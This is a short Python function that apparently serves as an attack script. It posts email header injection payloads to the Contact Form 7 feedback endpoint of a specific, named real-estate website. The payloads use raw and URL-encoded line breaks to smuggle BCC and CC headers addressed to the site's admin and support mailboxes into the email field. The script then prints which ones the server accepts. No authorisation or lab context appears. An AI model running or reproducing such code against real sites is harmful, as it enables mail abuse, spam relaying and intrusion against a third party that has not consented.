def email_injection():
    """Inject malicious emails via Contact Form 7"""
    
    # Email header injection payloads
    email_payloads = [
        "hacker@evil.com\nBCC: admin@tysons.co.ke",
        "hacker@evil.com\r\nCC: all@tysons.co.ke",
        "hacker@evil.com%0aBCC:%20admin@tysons.co.ke",
        "hacker@evil.com%0d%0aCC:%20support@tysons.co.ke"
    ]
    
    for email in email_payloads:
        data = {
            '_wpcf7': '123',
            'your-email': email,
            'your-name': 'Test',
            'your-message': 'This is a test message'
        }
        
        response = requests.post(
            "https://www.tysons.co.ke/properties/wp-json/contact-form-7/v1/contact-forms/123/feedback",
            data=data
        )
        
        if response.status_code == 200:
            print(f"[+] Email injection possible with: {email}")
